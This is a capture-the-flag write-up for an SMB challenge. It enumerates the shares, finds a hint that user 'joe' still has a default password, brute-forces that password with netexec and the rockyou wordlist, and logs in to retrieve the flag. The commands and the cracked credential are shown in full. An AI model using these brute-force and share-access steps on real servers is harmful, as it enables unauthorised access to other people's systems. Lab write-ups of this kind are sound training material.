## Printer Shares 2<br>${\color{grey}\scriptsize General\ Skills}$

### Description
A Secure Printer is now in use. I’m confident no one can leak the message again... or can you?

### To Summarize
In the challenge the SMB server has two disk shares, namely `shares` and `secure-shares`. The flag will be found in the latter. In `shares` there are multiple files, `notification.txt` is of importance to us. From it we get a few details, namely that `joe` is a valid username and that the password has been set to default. So we just have to brute-force using `rockyou.txt` to get the password. With that we can log in to `secure-shares` and get the flag 

### Solution
- Run `nc -vz xebec.cylabacademy.net 15471` to get the SMB server `IP_ADDR`
- Get the list of disk shares:
    ```shell
    $ smbclient -L //77.113.98.131 -p 15471 -N
    Sharename       Type      Comment
    ---------       ----      -------
    shares          Disk      Public Share With Guests
    secure-shares   Disk      Printer for internal usage only
    IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
    ```
- Get `notification.txt` from `shares`:
    ```
    Hi Joe,

    We’ve identified a vulnerability in this printer. Until the issue is resolved, please use an alternative printer.

    If you have never logged into the printer before, please note that the default password is currently in use.

    Best,
    The Operator Team
    ```
- Using `netexec smb` we brute-force throught `rockyou.txt`:
    ```shell
    $ netexec smb xebec.cylabacademy.net --port 15471 -u 'joe' -p /usr/share/wordlists/rockyou.txt --ignore-pw-decoding
    SMB         77.113.98.131   15471  CHALLENGE        [*] Unix - Samba (name:CHALLENGE) (domain:CHALLENGE) (signing:True) (SMBv1:None) (Null Auth:True)
    SMB         77.113.98.131   15471  CHALLENGE        [-] CHALLENGE\joe:123456 STATUS_LOGON_FAILURE 
    SMB         77.113.98.131   15471  CHALLENGE        [-] CHALLENGE\joe:12345 STATUS_LOGON_FAILURE 
    SMB         77.113.98.131   15471  CHALLENGE        [-] CHALLENGE\joe:123456789 STATUS_LOGON_FAILURE 
    SMB         77.113.98.131   15471  CHALLENGE        [-] CHALLENGE\joe:password STATUS_LOGON_FAILURE 
    .........
    .........
    SMB         77.113.98.131   15471  CHALLENGE        [+] CHALLENGE\joe:popcorn 
    ```
- Log in to `secure-shell` and get `flag.txt`:
    ```shell
    $ smbclient //77.113.98.131/secure-shares -p 15471 -U joe --password popcorn
    smb: \> get flag.txt
    getting file \flag.txt of size 44 as flag.txt (0.0 KiloBytes/sec) (average 0.0 KiloBytes/sec)
    ```